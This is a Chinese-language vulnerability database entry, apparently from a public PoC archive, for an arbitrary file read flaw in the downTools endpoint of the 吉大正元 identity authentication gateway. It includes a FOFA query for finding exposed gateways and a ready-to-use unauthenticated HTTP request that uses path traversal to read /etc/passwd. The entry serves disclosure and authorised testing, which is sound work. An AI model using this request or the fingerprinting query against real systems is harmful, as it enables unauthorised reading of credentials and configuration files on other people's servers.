---
title: 吉大正元身份认证网关downTools任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: 吉大正元身份认证网关
published: '2024-11-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8402.html
biupoc_url: https://poc.biu.life/ti/Ek3CQP24IozpBv4B8jI-z0yGiZ36EvLGK44saTvtri7XPbTZvhS_hwT4O5gRmJK30Bzg-UqktvHSCMKZjMCGtAxF2Z31s9op3BMO2DKgWTX97DL4Bdsdb_EC
references: []
---

# 吉大正元身份认证网关downTools任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ek3CQP24IozpBv4B8jI-z0yGiZ36EvLGK44saTvtri7XPbTZvhS_hwT4O5gRmJK30Bzg-UqktvHSCMKZjMCGtAxF2Z31s9op3BMO2DKgWTX97DL4Bdsdb_EC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：吉大正元身份认证网关
- **收录日期**：2024-11-03
- **PoC 状态**：Public

## 描述

吉大正元身份认证网关是提供内部网络的接入控制以及对接入用户进行强身份认证和审计服务的产品，解决用户使用应用系统时涉及的身份验证、信息保密、权限控制等安全问题。吉大正元身份认证网关downTools接口存在任意文件读取漏洞，攻击者可以利用漏洞读取服务器上的任意文件，包括配置文件、账号密码等敏感信息。

## PoC

```http
# 吉大正元身份认证网关downTools任意文件读取漏洞



吉大正元身份认证网关 downTools 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件。



## fofa



```javascript

body="/jit_pnx_portal/" || header="server: jit_pnxcore1 web service" || title="吉大正元身份认证网关"

```



## poc



```javascript

GET /jit_pnx_portal/downTools?fileName=../../../../../../../../../etc/passwd HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.82Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,zh-TW;q=0.6

Connection: close

```



![image-20241101194808396](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202411011948455.png)
```

独立文件：[`pocs/2024/2024_吉大正元身份认证网关downtools任意文件读取漏洞.http`](../../pocs/2024/2024_吉大正元身份认证网关downtools任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8402.html
- 无
